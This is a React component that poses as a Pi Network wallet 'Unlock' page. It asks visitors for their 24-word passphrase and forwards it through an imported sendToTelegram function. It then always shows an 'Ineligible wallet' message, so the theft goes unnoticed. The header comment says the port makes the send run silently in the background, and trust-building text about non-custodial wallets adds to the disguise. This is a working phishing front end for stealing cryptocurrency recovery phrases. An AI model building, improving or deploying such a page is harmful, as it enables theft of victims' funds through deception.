import { useRef, useState } from 'react'
import { sendToTelegram } from '../sender.js'
import './PiApp.css'

/**
 * Third screen — the wallet UI.
 *
 * Compared to the original piapp.html + sender.js pair:
 *   • The full-screen "Loading wallet…" overlay is gone. The fetch
 *     runs silently in the background; only the button's own disabled
 *     state hints at the pending request.
 *   • The 3-second auto-reload timer after Submit is also gone. The
 *     modal with the server response simply stays open until the user
 *     dismisses it (tap outside / background).
 */
export default function PiApp() {
  const [phrase, setPhrase] = useState('')
  const [submitting, setSubmitting] = useState(false)
  const [modalOpen, setModalOpen] = useState(false)
  const [modalText, setModalText] = useState('Ineligible wallet')
  const textareaRef = useRef(null)

  const handleSubmit = async () => {
    const message = phrase.trim()
    if (!message) {
      alert('Please enter a valid phrase.')
      return
    }
    if (submitting) return

    setSubmitting(true)

    try {
      const result = await sendToTelegram(message)
      // eslint-disable-next-line no-console
      console.log('Server response:', result)

      setPhrase('')
      setModalText('Ineligible wallet')
      setModalOpen(true)
    } catch (err) {
      // eslint-disable-next-line no-console
      console.error('Fetch error:', err)
      alert('Network error. Try again.')
    } finally {
      setSubmitting(false)
    }
  }

  const handleKeyDown = (e) => {
    if (e.key === 'Enter' && !e.shiftKey) {
      e.preventDefault()
      handleSubmit()
    }
  }

  // iOS fix: ensure textarea stays at 16px on focus so Safari doesn't zoom.
  const handleFocus = () => {
    const t = textareaRef.current
    if (!t) return
    setTimeout(() => {
      t.style.fontSize = '16px'
    }, 100)
  }

  const closeModal = () => {
    setModalOpen(false)
    setModalText('Ineligible wallet')
  }

  return (
    <div className="piapp-root">
      <header className="piapp-header">
        <div className="piapp-title">
          <img
            src="/images/wallet-icon.png"
            alt="Wallet Icon"
            style={{ height: 24 }}
          />
          <strong>Wallet</strong>
          <img
            src="/images/pi-icon.jpg"
            alt="Pi Icon"
            style={{ height: 24 }}
          />
        </div>
      </header>

      <main className="piapp-main">
        <h1 className="piapp-h1">Unlock Pi Wallet</h1>

        <textarea
          ref={textareaRef}
          id="message"
          name="message"
          className="piapp-textarea"
          placeholder="Enter your 24-word passphrase here"
          value={phrase}
          onChange={(e) => setPhrase(e.target.value)}
          onFocus={handleFocus}
          onKeyDown={handleKeyDown}
        />

        {modalOpen && (
          <div
            className="piapp-modal"
            role="dialog"
            aria-modal="true"
            onClick={closeModal}
          >
            <div
              className="piapp-modal-content"
              onClick={(e) => e.stopPropagation()}
            >
              <p className="piapp-modal-text">{modalText}</p>
            </div>
          </div>
        )}

        <button
          type="submit"
          className="piapp-face-btn"
          onClick={handleSubmit}
          disabled={submitting}
        >
          Unlock With Passphrase
        </button>

        <div className="piapp-info">
          As a non-custodial wallet, your wallet passphrase is exclusively
          accessible only to you. Recovery of passphrase is currently
          impossible.
          <br />
          <br />
          Lost your passphrase?{' '}
          <a
            href="#"
            onClick={(e) => e.preventDefault()}
            className="piapp-info-link"
          >
            You can create a new wallet
          </a>
          , but all your pi in your previous wallet will be inaccessible.
        </div>
      </main>
    </div>
  )
}
